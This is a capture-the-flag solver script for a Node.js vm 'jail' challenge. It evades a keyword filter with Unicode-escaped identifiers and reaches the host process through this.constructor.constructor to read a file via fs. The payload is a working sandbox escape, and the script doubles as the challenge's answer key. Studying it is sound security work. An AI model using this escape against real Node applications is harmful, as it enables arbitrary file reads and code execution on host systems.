#!/usr/bin/env python3
"""Solution for misc-nodejail-vm ("paperdesk expressions").

The jail scans the line for `process`, `constructor`, `require`, `globalThis`,
`eval`, `Function`, `module`, `import` and `flag`, then runs it with
vm.runInNewContext(). Node's own documentation says vm is not a security
boundary, and this is why:

  * identifiers may be written with Unicode escapes - `constr\\u0075ctor` is the
    identifier `constructor` after parsing, but the raw text never contains it;
  * in a new context, `this.constructor.constructor` is the host Function, so
    `Function('return process')()` hands back the real process object;
  * `process.mainModule.require('fs')` then reads anything the daemon can.

The path is assembled as '/fl' + 'ag' for the same reason.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8092]
"""
import argparse
import re
import socket
import sys

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def payload() -> str:
    ctor = "constr\\u0075ctor"
    proc = "pr\\u006fcess"
    req = "req\\u0075ire"
    return (f"this.{ctor}.{ctor}('return {proc}')()"
            f".mainModule.{req}('fs')"
            ".readFileSync('/fl'+'ag','utf8')")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8092)
    args = ap.parse_args()

    src = payload()
    print(f"[*] payload: {src}")
    with socket.create_connection((args.host, args.port), timeout=10) as s:
        s.sendall(src.encode() + b"\n")
        s.settimeout(8)
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk

    text = out.decode("utf-8", "replace")
    print(text.strip())
    m = FLAG_RE.search(text)
    if not m:
        print("[-] no flag in the response")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
